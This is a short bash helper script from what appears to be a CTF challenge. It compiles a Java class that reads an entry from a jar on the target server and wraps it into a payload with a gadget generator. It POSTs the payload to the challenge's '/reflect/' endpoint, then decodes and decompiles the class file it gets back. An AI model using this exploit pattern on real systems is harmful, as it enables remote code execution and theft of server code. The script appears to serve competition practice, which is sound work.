#!/bin/bash
# 用法: ./fetchclass.sh <jar文件名> <class条目路径>
# 例:   ./fetchclass.sh random.jar ctf/blueshark/book/KleeBook.class
set -e
BASE="/home/shirobana/web/小蓝鲨的挑战"
JAR="$1"
ENTRY="$2"
echo "static final String JAR = \"/opt/bookshop/$JAR\";" > "$BASE/codes/ZRCfg.java"
sed "s#static final String JAR = .*#static final String JAR = \"/opt/bookshop/$JAR\";#; s#static final String ENTRY = .*#static final String ENTRY = \"$ENTRY\";#" "$BASE/codes/ZipRead.java" > "$BASE/codes/ZRRun.java"
sed -i 's/public class ZipRead/public class ZRRun/' "$BASE/codes/ZRRun.java"
cd "$BASE"
javac -cp orginals/latch.jar -d classes codes/ZRRun.java
java -cp classes:orginals/latch.jar Gen classes/ZRRun.class > payloads/payload_zr.txt
curl -sS -m 20 -X POST --data-urlencode "b64@payloads/payload_zr.txt" http://challenge.imxbt.cn:30229/reflect/ -o payloads/zr.b64
base64 -d payloads/zr.b64 > "payloads/ModuleGateServlet.class"
mkdir -p "payloads/decomp"
java -jar /home/shirobana/web/cfr.jar "payloads/ModuleGateServlet.class" --outputdir payloads/decomp 2>/dev/null
echo "OK: payloads/decomp/ModuleGateServlet.java"
